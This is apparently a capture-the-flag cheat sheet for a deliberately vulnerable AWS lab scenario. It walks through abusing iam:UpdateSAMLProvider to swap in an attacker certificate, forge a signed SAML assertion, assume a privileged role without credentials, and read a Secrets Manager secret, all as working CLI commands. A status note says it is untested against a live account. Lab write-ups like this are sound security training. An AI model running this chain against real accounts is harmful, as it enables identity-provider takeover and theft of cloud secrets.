# saml_provider_hijack Cheat Sheet

> **Status note:** this walkthrough (and the `forge_saml_assertion.py` helper it uses) has not
> yet been exercised against a live AWS account. The IAM/STS mechanics are correct as documented
> by AWS, but exact acceptance behavior (assertion field strictness, `<Signature>` placement,
> clock skew tolerance) needs to be confirmed on a real `create` → exploit → `destroy` run before
> this scenario is considered final. See the repo's `saml_provider_hijack` scenario notes for
> known open items.

### 1. Configure the AWS CLI with Priya's credentials

```bash
aws configure --profile priya
# Access Key ID and Secret Access Key are in start.txt
```

### 2. Enumerate Priya's own permissions

```bash
aws iam list-user-policies --user-name priya_<cloudgoat_id> --profile priya
aws iam get-user-policy --user-name priya_<cloudgoat_id> --policy-name IdPCertificateRotation --profile priya
```

You'll see three statements:
- `RotateCorpIdPCertificate` — `iam:GetSAMLProvider` / `iam:UpdateSAMLProvider`, scoped to one specific SAML provider ARN.
- `DiscoverFederatedRoles` — `iam:ListSAMLProviders`, `iam:ListRoles`, `iam:GetRole`.
- `SelfEnumeration` — read-only access to Priya's own user/policies.

The interesting permission is `iam:UpdateSAMLProvider`. It's scoped to a single provider, but nothing scopes *what metadata* you're allowed to push — and that metadata is what AWS uses to validate every future SAML assertion that provider vouches for.

### 3. Identify the corporate identity provider

```bash
aws iam list-saml-providers --profile priya
```

```bash
aws iam get-saml-provider --saml-provider-arn <corp-idp-arn> --profile priya
```

Note the provider's ARN (`arn:aws:iam::<account>:saml-provider/cg_corp_idp_<cloudgoat_id>`) — this is the one Priya is allowed to update.

### 4. Find the role that trusts it

```bash
aws iam list-roles --profile priya
```

Look for a role named like `cg_secretsmanager_saml_provider_hijack_<cloudgoat_id>`, then inspect its trust policy:

```bash
aws iam get-role --role-name cg_secretsmanager_saml_provider_hijack_<cloudgoat_id> --profile priya
```

The `AssumeRolePolicyDocument` shows:

```json
{
  "Effect": "Allow",
  "Principal": { "Federated": "arn:aws:iam::<account>:saml-provider/cg_corp_idp_<cloudgoat_id>" },
  "Action": "sts:AssumeRoleWithSAML",
  "Condition": { "StringEquals": { "SAML:aud": "https://signin.aws.amazon.com/saml" } }
}
```

Take note of the role's ARN and the required `SAML:aud` value — you'll need both.

### 5. Generate your own certificate

```bash
openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout attacker_key.pem -out attacker_cert.pem \
  -days 365 -subj "/CN=attacker.cloudgoat.internal"
```

### 6. Build replacement metadata and push it

Wrap your certificate's bare base64 (no PEM header/footer) into a minimal IdP metadata document:

```bash
CERT_B64=$(grep -v -- '-----' attacker_cert.pem | tr -d '\n')

cat > evil-metadata.xml <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<md:EntityDescriptor xmlns:md="urn:oasis:names:tc:SAML:2.0:metadata" entityID="https://attacker.cloudgoat.internal/metadata">
  <md:IDPSSODescriptor WantAuthnRequestsSigned="false" protocolSupportEnumeration="urn:oasis:names:tc:SAML:2.0:protocol">
    <md:KeyDescriptor use="signing">
      <ds:KeyInfo xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
        <ds:X509Data>
          <ds:X509Certificate>${CERT_B64}</ds:X509Certificate>
        </ds:X509Data>
      </ds:KeyInfo>
    </md:KeyDescriptor>
    <md:NameIDFormat>urn:oasis:names:tc:SAML:2.0:nameid-format:persistent</md:NameIDFormat>
    <md:SingleSignOnService Binding="urn:oasis:names:tc:SAML:2.0:bindings:HTTP-Redirect" Location="https://attacker.cloudgoat.internal/sso" />
  </md:IDPSSODescriptor>
</md:EntityDescriptor>
EOF

aws iam update-saml-provider \
  --saml-provider-arn <corp-idp-arn> \
  --saml-metadata-document file://evil-metadata.xml \
  --profile priya
```

The corporate identity provider now trusts your certificate instead of the real one.

### 7. Forge and sign a SAML assertion

Use the scenario's helper script (`assets/forge_saml_assertion.py`):

```bash
pip install -r assets/requirements.txt

python3 assets/forge_saml_assertion.py \
  --role-arn <secretsmanager-role-arn> \
  --provider-arn <corp-idp-arn> \
  --key attacker_key.pem \
  --cert attacker_cert.pem \
  --audience https://signin.aws.amazon.com/saml \
  --out assertion.b64
```

### 8. Assume the role — no IAM credentials needed

`AssumeRoleWithSAML` authenticates via the assertion itself, not via a SigV4-signed request, so this call works with `--no-sign-request` even though Priya's policy never granted any `sts:*` permission:

```bash
aws sts assume-role-with-saml --no-sign-request \
  --role-arn <secretsmanager-role-arn> \
  --principal-arn <corp-idp-arn> \
  --saml-assertion file://assertion.b64
```

### Expected output

Temporary credentials for the role:

```
"AccessKeyId": "ASIA..."
"SecretAccessKey": "..."
"SessionToken": "..."
```

Configure a profile with them:

```
[loot]
aws_access_key_id = ASIA...
aws_secret_access_key = ...
aws_session_token = ...
```

### 9. Retrieve the flag

```bash
aws secretsmanager get-secret-value --secret-id cg_secret_<cloudgoat_id> --profile loot | grep flag
```

## Recap

By abusing a permission intended for routine certificate maintenance, we:
1. Identified that `iam:UpdateSAMLProvider` lets us fully replace an identity provider's trust anchor, not just "rotate" it.
2. Found the role that federates with that provider and the `SAML:aud` condition it requires.
3. Pushed our own certificate into the provider's metadata.
4. Forged and signed a SAML assertion for that role using our own key.
5. Called `sts:AssumeRoleWithSAML` — an API that requires no pre-existing AWS credentials — to obtain the role's temporary credentials.
6. Retrieved the flag from Secrets Manager.
